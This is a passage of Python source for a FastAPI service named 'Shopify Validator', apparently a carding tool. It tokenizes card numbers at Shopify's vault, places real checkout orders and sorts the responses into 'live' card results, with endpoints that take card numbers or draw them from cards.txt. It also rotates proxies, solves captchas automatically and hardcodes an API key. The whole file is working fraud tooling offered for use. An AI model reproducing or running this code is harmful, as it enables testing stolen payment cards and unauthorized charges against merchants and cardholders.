                vault_headers["shopify-identification-signature"] = ident_sig

            vault_endpoints = [
                "https://checkout.pci.shopifyinc.com/sessions",
                "https://deposit.shopifycs.com/sessions",
            ]

            token = None
            for use_sig in ([True, False] if ident_sig else [False]):
                hdrs = dict(vault_headers)
                if not use_sig and "shopify-identification-signature" in hdrs:
                    del hdrs["shopify-identification-signature"]
                try:
                    vr = await asyncio.wait_for(
                        direct_session.post(
                            vault_endpoints[0], json=vault_payload,
                            headers=hdrs,
                            timeout=TOKEN_TIMEOUT,
                        ),
                        timeout=TOKEN_TIMEOUT,
                    )
                    if vr.status_code == 200:
                        vd = orjson.loads(vr.content)
                        token = vd.get("id")
                        if token:
                            break
                except (asyncio.TimeoutError, RequestsError) as ex:
                    log.debug("vault primary timeout: %s", ex)
                    continue
                except Exception as ex:
                    log.debug("vault primary error: %s", ex)
                    continue

            if not token:
                try:
                    vr = await asyncio.wait_for(
                        direct_session.post(
                            vault_endpoints[1], json=vault_payload,
                            headers={k: v for k, v in vault_headers.items()
                                     if k != "shopify-identification-signature"},
                            timeout=TOKEN_TIMEOUT,
                        ),
                        timeout=TOKEN_TIMEOUT,
                    )
                    if vr.status_code == 200:
                        vd = orjson.loads(vr.content)
                        token = vd.get("id")
                except Exception as ex:
                    log.debug("vault fallback failed: %s", ex)

            if not token:
                return _r("TOKENIZATION_FAILED",
                          message="Card vault rejected tokenization",
                          is_site_error=True)

            billing_addr = {
                "streetAddress": {
                    "address1": street, "address2": "", "city": city,
                    "countryCode": country_code, "postalCode": s_zip,
                    "firstName": first, "lastName": last,
                    "zoneCode": state, "phone": phone,
                }
            }

            def _build_submit_body() -> dict:
                submit_deliv_line = copy.deepcopy(deliv_vars["delivery"]["deliveryLines"][0])
                submit_deliv_line["selectedDeliveryStrategy"] = {
                    "deliveryStrategyByHandle": {
                        "handle": delivery_strategy, "customDeliveryRate": False
                    },
                    "options": {"phone": phone},
                }
                submit_deliv_line["expectedTotalPrice"] = {"any": True}

                submit_merch = copy.deepcopy(deliv_vars["merchandise"])
                for ml in submit_merch.get("merchandiseLines", []):
                    ml["expectedTotalPrice"] = {"any": True}

                return {
                    "query": MUTATION_SUBMIT,
                    "variables": {
                        "input": {
                            "sessionInput":       {"sessionToken": sst},
                            "queueToken":         queue_token or "",
                            "discounts":          {"lines": [], "acceptUnexpectedDiscounts": True},
                            "delivery": {
                                "deliveryLines":              [submit_deliv_line],
                                "noDeliveryRequired":         [],
                                "useProgressiveRates":        True,
                                "prefetchShippingRatesStrategy": None,
                                "supportsSplitShipping":      True,
                            },
                            "merchandise":  submit_merch,
                            "payment": {
                                "totalAmount": {"any": True},
                                "paymentLines": [{
                                    "paymentMethod": {
                                        "directPaymentMethod": {
                                            "paymentMethodIdentifier": payment_identifier,
                                            "sessionId":               token,
                                            "billingAddress":          billing_addr,
                                            "cardSource":              None,
                                        }
                                    },
                                    "amount": {"any": True},
                                    "dueAt": None,
                                }],
                                "billingAddress": billing_addr,
                            },
                            "buyerIdentity":      copy.deepcopy(deliv_vars["buyerIdentity"]),
                            "taxes": {
                                "proposedAllocations":         None,
                                "proposedTotalAmount":         {"any": True},
                                "proposedTotalIncludedAmount": None,
                                "proposedMixedStateTotalAmount": None,
                                "proposedExemptions":          [],
                            },
                            "tip":                {"tipLines": []},
                            "note":               {"message": None, "customAttributes": []},
                            "localizationExtension": {"fields": []},
                            "nonNegotiableTerms": None,
                            "optionalDuties":     {"buyerRefusesDuties": False},
                            **({"checkpointData": checkpoint_data} if checkpoint_data else {}),
                        },
                        "attemptToken": attempt_token,
                        "metafields": [],
                        "analytics": {"requestUrl": checkout_url},
                    },
                    "operationName": "SubmitForCompletion",
                }

            s_resp: dict = {}
            s_data: dict = {}
            for submit_attempt in range(2):
                try:
                    sr = await asyncio.wait_for(
                        direct_session.post(
                            graphql_url,
                            params={"operationName": "SubmitForCompletion"},
                            headers=gql_headers,
                            json=_build_submit_body(),
                            timeout=SUBMIT_TIMEOUT,
                        ),
                        timeout=SUBMIT_TIMEOUT,
                    )
                    s_resp = orjson.loads(sr.content)
                    _sub_sst = sr.headers.get("x-checkout-one-session-token")
                    if _sub_sst:
                        sst = _sub_sst
                        gql_headers["x-checkout-one-session-token"] = sst
                except (asyncio.TimeoutError, RequestsError):
                    return _r("TIMEOUT", message="Submit timed out", is_site_error=True)
                except Exception as ex:
                    log.debug("submit exception: %s", ex)
                    return _r("SUBMIT_FAILED", message=str(ex)[:100], is_site_error=True)

                s_data = (s_resp.get("data") or {}).get("submitForCompletion") or {}
                if not s_data:
                    errs = s_resp.get("errors") or []
                    if errs:
                        for err_item in errs:
                            for fld in ("code", "message"):
                                val = str(err_item.get(fld) or "").upper()
                                if val:
                                    norm = _normalize_response(val)
                                    if norm != "CARD_DECLINED":
                                        approved = "True" if norm in ("INSUFFICIENT_FUNDS", "INVALID_CVC", "3DS_REQUIRED") else "False"
                                        return _r(norm, approved=approved, message=val[:120])
                    return _r("GRAPHQL_ERROR", message="Empty submit response", is_site_error=True)

                stype = s_data.get("__typename", "")

                if stype == "SubmitRejected":
                    sub_errs = s_data.get("errors") or []
                    all_confirmable = all(
                        e.get("__typename") == "ConfirmChangeViolation" for e in sub_errs
                    ) if sub_errs else False
                    if all_confirmable and submit_attempt < 1:
                        await asyncio.sleep(0.3)
                        continue
                break

            stype = s_data.get("__typename", "")

            if stype in ("SubmitSuccess", "SubmittedForCompletion", "SubmitAlreadyAccepted"):
                receipt = s_data.get("receipt") or {}
                rtype   = receipt.get("__typename", "")

                if rtype == "ProcessedReceipt":
                    return _r("ORDER_PLACED", charged="True", approved="True",
                              message="Order placed successfully")
                if rtype == "ActionRequiredReceipt":
                    return _r("3DS_REQUIRED", approved="True",
                              message="3D Secure challenge required")
                if rtype == "FailedReceipt":
                    pe      = receipt.get("processingError") or {}
                    pe_type = pe.get("__typename", "")
                    if pe_type in ("InventoryClaimFailure", "InventoryReservationFailure"):
                        return _r("NO_PRODUCT", message="Inventory failure", is_site_error=True)
                    if pe_type == "OrderCreationFailure":
                        return _r("ORDER_CREATION_FAILED",
                                  message="Order creation failure",
                                  is_site_error=True)
                    code = str(pe.get("code") or "").upper()
                    msg  = str(pe.get("messageUntranslated") or "").upper()
                    raw  = code if code and code not in ("GENERIC_ERROR", "") else msg
                    norm = _normalize_response(raw) if raw else "CARD_DECLINED"
                    approved = "True" if norm in ("INSUFFICIENT_FUNDS", "INVALID_CVC",
                                                   "3DS_REQUIRED", "EXPIRED_CARD") else "False"
                    return _r(norm, approved=approved,
                              message=(code or msg or norm)[:120])

                rid = receipt.get("id")
                if rid:
                    poll_body = {
                        "query":         QUERY_POLL,
                        "variables":     {"receiptId": rid, "sessionToken": sst},
                        "operationName": "PollForReceipt",
                    }
                    await asyncio.sleep(1)
                    for _ in range(4):
                        try:
                            pr = await asyncio.wait_for(
                                direct_session.post(
                                    graphql_url,
                                    params={"operationName": "PollForReceipt"},
                                    headers=gql_headers,
                                    json=poll_body,
                                    timeout=SUBMIT_TIMEOUT,
                                ),
                                timeout=SUBMIT_TIMEOUT,
                            )
                            pd = (orjson.loads(pr.content)).get("data", {}).get("receipt") or {}
                            pt = pd.get("__typename", "")
                            if pt == "ProcessedReceipt":
                                return _r("ORDER_PLACED", charged="True", approved="True",
                                          message="Order placed successfully")
                            if pt == "ActionRequiredReceipt":
                                return _r("3DS_REQUIRED", approved="True",
                                          message="3D Secure challenge required")
                            if pt == "FailedReceipt":
                                pe      = pd.get("processingError") or {}
                                pe_type = pe.get("__typename", "")
                                if pe_type in ("InventoryClaimFailure", "InventoryReservationFailure"):
                                    return _r("NO_PRODUCT", message="Inventory failure", is_site_error=True)
                                code = str(pe.get("code") or "").upper()
                                msg  = str(pe.get("messageUntranslated") or "").upper()
                                if code == "CAPTCHA_REQUIRED":
                                    return _r("CAPTCHA_REQUIRED", approved="False",
                                              message="Captcha required", is_site_error=True)
                                raw  = code if code and code not in ("GENERIC_ERROR", "") else msg
                                norm = _normalize_response(raw) if raw else "CARD_DECLINED"
                                approved = "True" if norm in ("INSUFFICIENT_FUNDS", "INVALID_CVC",
                                                               "3DS_REQUIRED", "EXPIRED_CARD") else "False"
                                return _r(norm, approved=approved,
                                          message=(code or msg or norm)[:120])
                            if pt in ("ProcessingReceipt", "WaitingReceipt"):
                                delay = pd.get("pollDelay", 3000) / 1000
                                await asyncio.sleep(min(delay, 3))
                                continue
                        except Exception:
                            pass
                        break

                return _r("CARD_DECLINED", message="Unclassified receipt response")

            if stype == "SubmitFailed":
                reason = str(s_data.get("reason") or "")
                return _r(_normalize_response(reason), message=reason[:120])

            if stype == "SubmitRejected":
                errs = s_data.get("errors") or []
                if errs:
                    best_code = "CARD_DECLINED"
                    best_msg  = ""
                    for err_item in errs:
                        for fld in ("code", "nonLocalizedMessage", "localizedMessage",
                                    "localizedMessageHtml"):
                            val = str(err_item.get(fld) or "").upper()
                            if not val or val in ("GENERIC_ERROR", "PAYMENT_FAILED",
                                                  "PAYMENT ERROR"):
                                continue
                            norm = _normalize_response(val)
                            if norm != "CARD_DECLINED":
                                best_code = norm
                                best_msg  = val
                                break
                        if best_code != "CARD_DECLINED":
                            break
                    approved = "True" if best_code in ("INSUFFICIENT_FUNDS", "INVALID_CVC",
                                                       "3DS_REQUIRED", "EXPIRED_CARD") else "False"
                    return _r(best_code, approved=approved,
                              message=(best_msg or best_code)[:120])
                return _r("CARD_DECLINED", message="No error detail")

            if stype == "Throttled":
                return _r("THROTTLED", message="Throttled by Shopify", is_site_error=True)
            if stype == "CheckpointDenied":
                return _r("CHECKPOINTDENIED", message="Checkpoint denied", is_site_error=True)

            return _r("CARD_DECLINED", message=f"Unknown submit type: {stype}")

        except (asyncio.TimeoutError, RequestsError):
            return _r("TIMEOUT", message="Request timed out", is_site_error=True)
        except Exception as ex:
            log.debug("validate_card exception: %s", ex, exc_info=True)
            err_str = f"{type(ex).__name__}: {str(ex)[:100]}"
            err_lower = err_str.lower()
            if any(k in err_lower for k in ("proxy", "tunnel", "407",
                                             "could not connect to proxy",
                                             "connection to proxy")):
                return _r("PROXY_ERROR", message=err_str, proxy_dead=True, is_site_error=True)
            return _r("SITE_ERROR", message=err_str, is_site_error=True)
        finally:
            if direct_owned:
                try:
                    res = direct_session.close()
                    if asyncio.iscoroutine(res):
                        await res
                except Exception:
                    pass
            if owned:
                res = session.close()
                if asyncio.iscoroutine(res):
                    await res


LIVE_RESPONSES = frozenset({
    "ORDER_PLACED", "3DS_REQUIRED", "INSUFFICIENT_FUNDS",
    "CARD_DECLINED", "INVALID_CVC", "EXPIRED_CARD",
    "INVALID_CARD", "THROTTLED",
})


@app.get("/shopify")
async def shopify_route(
    site:      str           = Query(..., description="Shopify store URL or cart permalink"),
    cc:        Optional[str] = Query(None, description="cc|mm|yy|cvv or cc|mm|yyyy|cvv"),
    proxy:     Optional[str] = Query(None, description="ip:port or ip:port:user:pass"),
    max_price: Optional[float] = Query(None, description="Max product price override"),
    key:       Optional[str] = Query(None, description="API key"),
):
    if VALID_API_KEYS and (not key or key not in VALID_API_KEYS):
        log.warning("Rejected request — invalid key: %r", key)
        return JSONResponse(
            {"error": "Invalid or missing API key", "Response": "API_AUTH_ERROR"},
            status_code=401,
        )

    if not site:
        return JSONResponse({"error": "Missing 'site' parameter"}, status_code=400)

    if cc:
        card = _parse_card(cc)
        if not card:
            return JSONResponse(
                {"error": "Bad card format. Use cc|mm|yy|cvv or cc|mm|yyyy|cvv"},
                status_code=400,
            )
    else:
        cards = _get_cards()
        if not cards:
            return JSONResponse(
                {"error": "No cards available. Create cards.txt with one cc|mm|yy|cvv per line."},
                status_code=400,
            )
        card = random.choice(cards)

    result = await validate_card(
        card["cc"], card["month"], card["year"], card["cvv"],
        site, proxy_str=proxy, max_price=max_price,
    )
    _stats[f"response_{result.get('Response', 'UNKNOWN')}"] += 1

    return JSONResponse(result)


@app.get("/check")
async def check_route(
    site:      str           = Query(..., description="Shopify store URL or cart permalink"),
    card:      Optional[str] = Query(None, description="cc|mm|yy|cvv or cc|mm|yyyy|cvv"),
    proxy:     Optional[str] = Query(None, description="ip:port or ip:port:user:pass"),
    max_price: Optional[float] = Query(None, description="Max product price override"),
    key:       Optional[str] = Query(None, description="API key"),
):
    if VALID_API_KEYS and (not key or key not in VALID_API_KEYS):
        log.warning("Rejected request — invalid key: %r", key)
        return JSONResponse(
            {"error": "Invalid or missing API key", "Response": "API_AUTH_ERROR"},
            status_code=401,
        )

    if not site:
        return JSONResponse({"error": "Missing 'site' parameter"}, status_code=400)

    if card:
        parsed = _parse_card(card)
        if not parsed:
            return JSONResponse(
                {"error": "Bad card format. Use cc|mm|yy|cvv or cc|mm|yyyy|cvv"},
                status_code=400,
            )
    else:
        cards = _get_cards()
        if not cards:
            return JSONResponse(
                {"error": "No cards available. Create cards.txt with one cc|mm|yy|cvv per line."},
                status_code=400,
            )
        parsed = random.choice(cards)

    site = site.strip()
    ourl = site if site.startswith("http") else f"https://{site}"

    result = await validate_card(
        parsed["cc"], parsed["month"], parsed["year"], parsed["cvv"],
        ourl, proxy_str=proxy, max_price=max_price,
    )

    response_code = result.get("Response", "")
    _stats[f"response_{response_code or 'UNKNOWN'}"] += 1
    return JSONResponse({
        "valid":         response_code in LIVE_RESPONSES,
        "site":          site,
        "product":       result.get("Product", ""),
        "price":         result.get("Price", "0.00"),
        "card_response": response_code,
        "gate":          result.get("Gateway", "UNKNOWN"),
        "approved":      result.get("Approved", "False"),
        "charged":       result.get("Charged", "False"),
        "time":          result.get("Time", ""),
    })


@app.get("/health")
async def health_route():
    cards  = _get_cards()
    return JSONResponse({
        "status":            "ok",
        "version":           "3.9.0",
        "cards_loaded":      len(cards),
        "pool_size":         POOL_SIZE,
        "pool_per_host":     POOL_PER_HOST,
        "site_concurrency":  SITE_CONCURRENCY,
        "proxied_timeout":   PROXIED_CALL_TIMEOUT,
        "permalink_rotations": PERMALINK_MAX_PROXY_ROTATIONS,
        "fast_timeout":      FAST_TIMEOUT,
        "req_timeout":       REQUEST_TIMEOUT,
        "token_timeout":     TOKEN_TIMEOUT,
        "submit_timeout":    SUBMIT_TIMEOUT,
        "cache_ttl":         CACHE_TTL,
        "max_price":         MAX_PRICE,
        "keys_configured":   len(VALID_API_KEYS),
        "captcha_enabled":   True,
    })


@app.get("/stats")
async def stats_route():
    return JSONResponse(dict(_stats))


@app.post("/cache/clear")
async def cache_clear_route():
    count = len(_product_cache)
    _product_cache.clear()
    return JSONResponse({"cleared": count})


@app.post("/reload")
async def reload_route():
    _reload_cards()
    return JSONResponse({"cards_loaded": len(_cards_cache)})


@app.get("/")
async def root():
    return JSONResponse({
        "status": "online",
        "version": "3.9.0",
        "endpoints": {
            "/shopify": "GET ?site=site.com&cc=cc|mm|yy|cvv&key=oozaruhshop",
            "/check":   "GET ?site=site.com&card=cc|mm|yy|cvv&key=oozaruhshop",
            "/health":  "GET",
            "/stats":   "GET",
            "/docs":    "Swagger UI",
        },
        "captcha": "enabled",
    })


if __name__ == "__main__":
    print(f"[API] Shopify Validator v3.9 running -> http://0.0.0.0:{PORT}")
    print(f"[API] Swagger docs             -> http://0.0.0.0:{PORT}/docs")
    print(f"[API] API key required          -> key=oozaruhshop")
    print(f"[API] Captcha solver            -> ENABLED (realapi.dev)")
    print(f"[API] MAX_PRICE                 -> ${MAX_PRICE:.2f}")
    print(f"[API] SITE_CONCURRENCY          -> {SITE_CONCURRENCY}")
    print(f"[API] PROXIED_CALL_TIMEOUT      -> {PROXIED_CALL_TIMEOUT}s")
    print(f"[API] PERMALINK_MAX_ROTATIONS   -> {PERMALINK_MAX_PROXY_ROTATIONS} (retry on fresh proxy)")
    uvicorn.run(app, host="0.0.0.0", port=PORT, log_level="info")
